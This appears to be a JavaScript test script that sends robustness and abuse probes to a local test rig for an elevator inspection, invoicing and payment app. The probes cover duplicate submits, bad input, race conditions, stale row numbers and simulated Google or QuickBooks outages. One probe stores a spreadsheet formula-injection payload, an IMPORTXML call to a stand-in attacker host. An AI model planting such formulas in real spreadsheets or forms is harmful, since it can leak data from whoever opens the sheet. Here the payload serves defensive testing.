// Round-1 API attacks against the test rig. Prints one JSON line per probe:
// { id, did, observed } — judged by a person into findings.md.
import { api, KEY, reseed, state, outbox, faults, rowOf, cellOf, setCell, rows, col } from "./lib.mjs";

const only = process.argv[2] ? new RegExp(process.argv[2]) : null;
const results = [];
async function probe(id, did, fn) {
  if (only && !only.test(id)) return;
  let observed;
  try {
    observed = await fn();
  } catch (e) {
    observed = { threw: String(e) };
  }
  const r = { id, did, observed };
  results.push(r);
  console.log(JSON.stringify(r));
}
const roster = async () => (await api("GET", "/api/roster")).data.accounts.flatMap((a) => a.units);
const unit = async (okla) => (await roster()).find((u) => u.okla === okla);
const sheetRowsWith = (okla) => rows().filter((r) => (r[0] ?? "").trim() === okla).length;
const newEl = (okla, extra = {}) => ({ okla, building: "Attack " + okla, account: "Attack Co", email: `a${okla}@example.com`, cycle: "1", price: "$350.00", moneyPath: "Quote to PO to invoice", due: "3/1/2027", ...extra });

reseed();

/* ---------- new elevator form ---------- */
await probe("E1", "double-tap Save on New elevator (two identical POSTs at once)", async () => {
  const [a, b] = await Promise.all([api("POST", "/api/elevators", newEl("995001")), api("POST", "/api/elevators", newEl("995001"))]);
  return { statuses: [a.status, b.status], rowsWithThatOk: sheetRowsWith("995001") };
});
await probe("E2", "same OK # with a trailing space / leading zero", async () => {
  const a = await api("POST", "/api/elevators", newEl("990001 "));
  const b = await api("POST", "/api/elevators", newEl("0990001"));
  return { trailingSpace: a.status, leadingZero: b.status, leadingZeroRows: sheetRowsWith("0990001") };
});
await probe("E3", "nonsense values: OK # 'abc', cycle 0/-1/banana, due 2/30/2027, price -$50, email 'not an email'", async () => {
  const r = await api("POST", "/api/elevators", newEl("abc", { cycle: "banana", due: "2/30/2027", price: "-$50", email: "not an email" }));
  const r2 = await api("POST", "/api/elevators", newEl("995003", { cycle: "0" }));
  const r3 = await api("POST", "/api/elevators", newEl("995004", { cycle: "-1", due: "yesterday" }));
  return { abc: [r.status, cellOf("abc", "cycle"), cellOf("abc", "due"), cellOf("abc", "price"), cellOf("abc", "email")], cycle0: [r2.status, cellOf("995003", "cycle")], cycleNeg: [r3.status, cellOf("995004", "cycle"), cellOf("995004", "due")] };
});
await probe("E4", "formula injection in building/email", async () => {
  const r = await api("POST", "/api/elevators", newEl("995005", { building: '=IMPORTXML("http://evil.example","//a")', email: "=1+1" }));
  return { status: r.status, stored: [cellOf("995005", "building"), cellOf("995005", "email")] };
});
await probe("E5", "emoji + 5,000-char building name", async () => {
  const r = await api("POST", "/api/elevators", newEl("995006", { building: "🛗".repeat(50) + "x".repeat(5000) }));
  return { status: r.status, storedLength: cellOf("995006", "building").length };
});

/* ---------- lifecycle taps ---------- */
await probe("L1", "set Paid = Paid on an elevator that was never invoiced", async () => {
  const u = await unit("990001");
  const r = await api("POST", "/api/lifecycle", { row: u.row, okla: u.okla, col: "AD", value: "Paid" });
  return { status: r.status, data: r.data, paidCell: cellOf("990001", "paid"), invoiceCell: cellOf("990001", "invoice") };
});
await probe("L2", "set Visit = Inspected with no Trip day and no report", async () => {
  const u = await unit("990002");
  const r = await api("POST", "/api/lifecycle", { row: u.row, okla: u.okla, col: "Y", value: "Inspected" });
  return { status: r.status, data: r.data };
});
await probe("L3", "lifecycle write after someone inserted a row above (phone has old row #)", async () => {
  const u = await unit("990004");
  const s = state();
  s.sheets.Elevators.splice(2, 0, ["990099", "Inserted by hand"]);
  const { saveState } = await import("./lib.mjs");
  saveState(s);
  const r = await api("POST", "/api/lifecycle", { row: u.row, okla: u.okla, col: "W", value: "Waiting" });
  return { status: r.status, wroteTo: r.data.row, oldRow: u.row, rightElevator: cellOf("990004", "maintConfirm"), insertedRowTouched: cellOf("990099", "maintConfirm") };
});
await probe("L4", "Trip day 'tomorrow', 2/30, 1/1/1900, 1/1/2099", async () => {
  const u = await unit("990005");
  const out = {};
  for (const v of ["tomorrow", "2/30/2026", "1/1/1900", "1/1/2099"]) {
    const r = await api("POST", "/api/lifecycle", { row: u.row, okla: u.okla, col: "Z", value: v });
    out[v] = [r.status, r.data.error || r.data.value];
  }
  return out;
});

/* ---------- safety answer ---------- */
await probe("R1", "safety test Yes with future date / 13 months ago / 2-30", async () => {
  const u = await unit("990002");
  const out = {};
  for (const d of ["2030-01-01", "2025-10-01", "2026-02-30", "11/27/2026"]) {
    const r = await api("POST", "/api/records", { row: u.row, okla: u.okla, result: "Yes", date: d });
    out[d] = [r.status, r.data.error || "ok"];
  }
  return out;
});

/* ---------- billing (Make calls these) ---------- */
const readyToBill = (okla, price) => {
  setCell(okla, "report", "Sent");
  setCell(okla, "invoice", "");
  setCell(okla, "price", price);
};
await probe("B1", "invoice/run twice at the same moment for one elevator (Make retry / overlap)", async () => {
  readyToBill("990002", "$350.00");
  const row = rowOf("990002");
  const before = state().qb.invoices.length;
  const [a, b] = await Promise.all([api("POST", `/api/invoice/run?row=${row}`, undefined, KEY), api("POST", `/api/invoice/run?row=${row}`, undefined, KEY)]);
  return { a: a.data, b: b.data, quickbooksInvoicesCreated: state().qb.invoices.length - before };
});
await probe("B2", "how hand-typed prices get billed", async () => {
  const out = {};
  for (const [okla, p] of [["990015", "350 x2"], ["990016", "$1.250,00"], ["990017", "$350 (2 cars)"], ["990019", "350/yr"], ["990021", "TBD"]]) {
    readyToBill(okla, p);
    const r = await api("POST", `/api/invoice/run?row=${rowOf(okla)}`, undefined, KEY);
    out[p] = r.data.amount ?? r.data.skipped ?? r.data.error;
  }
  return out;
});
await probe("B3", "invoice/run after a row was inserted above (Make passes a stale row #)", async () => {
  readyToBill("990001", "$350.00");
  const staleRow = rowOf("990001");
  const s = state();
  s.sheets.Elevators.splice(1, 0, [...s.sheets.Elevators[rowOf("990009") - 1]].map((v, i) => (i === 0 ? "990098" : i === col("invoice") ? "" : i === col("report") ? "Sent" : v)));
  const { saveState } = await import("./lib.mjs");
  saveState(s);
  const r = await api("POST", `/api/invoice/run?row=${staleRow}`, undefined, KEY);
  return { billed: r.data.building, meantToBill: "990001", result: r.data };
});
await probe("B4", "payments/log twice at once (Paid row)", async () => {
  const row = rowOf("990010");
  const [a, b] = await Promise.all([api("POST", `/api/payments/log?row=${row}`, undefined, KEY), api("POST", `/api/payments/log?row=${row}`, undefined, KEY)]);
  return { a: a.data, b: b.data, paymentRows: state().sheets.Payments.length - 1 };
});
await probe("B5", "payments/log on 'Paid but never invoiced' (contradiction)", async () => {
  const r = await api("POST", `/api/payments/log?row=${rowOf("990018")}`, undefined, KEY);
  return { r: r.data, logged: state().sheets.Payments.slice(1).filter((x) => x[1] === "990018") };
});

/* ---------- master switch ---------- */
await probe("M1", "Config masterSwitch typed as 'OFF ', 'of', 'Paused', 'No', ''", async () => {
  const out = {};
  for (const v of ["OFF ", "of", "Paused", "No", ""]) {
    const s = state();
    s.sheets.Config.find((r) => r[0] === "masterSwitch")[1] = v;
    const { saveState } = await import("./lib.mjs");
    saveState(s);
    out[JSON.stringify(v)] = (await api("GET", "/api/switches/master", undefined, KEY)).data.master;
  }
  return out;
});

/* ---------- alerts ---------- */
await probe("P1", "alert run twice in a row, then once more after Config problemsSent is hand-cleared", async () => {
  reseed();
  const a = await api("POST", "/api/push/run", undefined, KEY);
  const b = await api("POST", "/api/push/run", undefined, KEY);
  const pushesAfterTwo = outbox().filter((o) => o.kind === "push").length;
  const s = state();
  s.sheets.Config.find((r) => r[0] === "alertsSent")[1] = "";
  const { saveState } = await import("./lib.mjs");
  saveState(s);
  await api("POST", "/api/push/run", undefined, KEY);
  const pushes = outbox().filter((o) => o.kind === "push");
  return { first: a.data.alert?.title, second: b.data.alert?.title ?? b.data, pushesAfterTwo, pushesAfterClear: pushes.length, texts: [...new Set(pushes.map((p) => p.text))] };
});
await probe("P2", "what the morning summary counts vs what Today shows", async () => {
  reseed();
  const r = await api("POST", "/api/push/run?summary=1", undefined, KEY);
  const sent = state().sheets.Config.find((x) => x[0] === "alertsSent")?.[1];
  return { title: r.data.alert?.title, keys: JSON.parse(sent || "{}").keys };
});

/* ---------- slow / failing Google ---------- */
await probe("F1", "Google Sheets hangs: how long does the 15-minute Make call take?", async () => {
  faults({ sheets: { hang: true } });
  const r = await api("GET", "/api/switches/master", undefined, KEY);
  faults({});
  return { status: r.status, ms: r.ms, data: r.data };
});
await probe("F2", "Google Sheets returns 500 twice then works: lifecycle tap", async () => {
  const u = await unit("990001");
  faults({ sheets: { status: 500, times: 2 } });
  const r = await api("POST", "/api/lifecycle", { row: u.row, okla: u.okla, col: "W", value: "Waiting" });
  faults({});
  return { status: r.status, ms: r.ms, data: r.data };
});
await probe("F3", "QuickBooks down during invoice/run", async () => {
  reseed();
  readyToBill("990002", "$350.00");
  faults({ qb: { status: 503 } });
  const r = await api("POST", `/api/invoice/run?row=${rowOf("990002")}`, undefined, KEY);
  faults({});
  return { status: r.status, data: r.data, invoiceCell: cellOf("990002", "invoice"), pushes: outbox().filter((o) => o.kind === "push").map((p) => p.text) };
});

/* ---------- columns moved by hand ---------- */
await probe("C1", "someone inserts a column (e.g. 'Floor plan') after Building in the sheet, then a lifecycle tap", async () => {
  reseed();
  const s = state();
  s.sheets.Elevators = s.sheets.Elevators.map((r, i) => [...r.slice(0, 2), i === 0 ? "Floor plan" : "", ...r.slice(2)]);
  const { saveState } = await import("./lib.mjs");
  saveState(s);
  const before = await unit("990001");
  const u = before;
  const r = await api("POST", "/api/lifecycle", { row: u?.row ?? 2, okla: "990001", col: "W", value: "Waiting" });
  const hdr = state().sheets.Elevators[0];
  return { appReadsCity: before?.city, appReadsEmail: before?.email, appReadsDue: before?.due, tapStatus: r.status, wroteIntoHeader: hdr[22], rowAfter: state().sheets.Elevators[1].slice(20, 25) };
});

console.error(`\n${results.length} probes`);
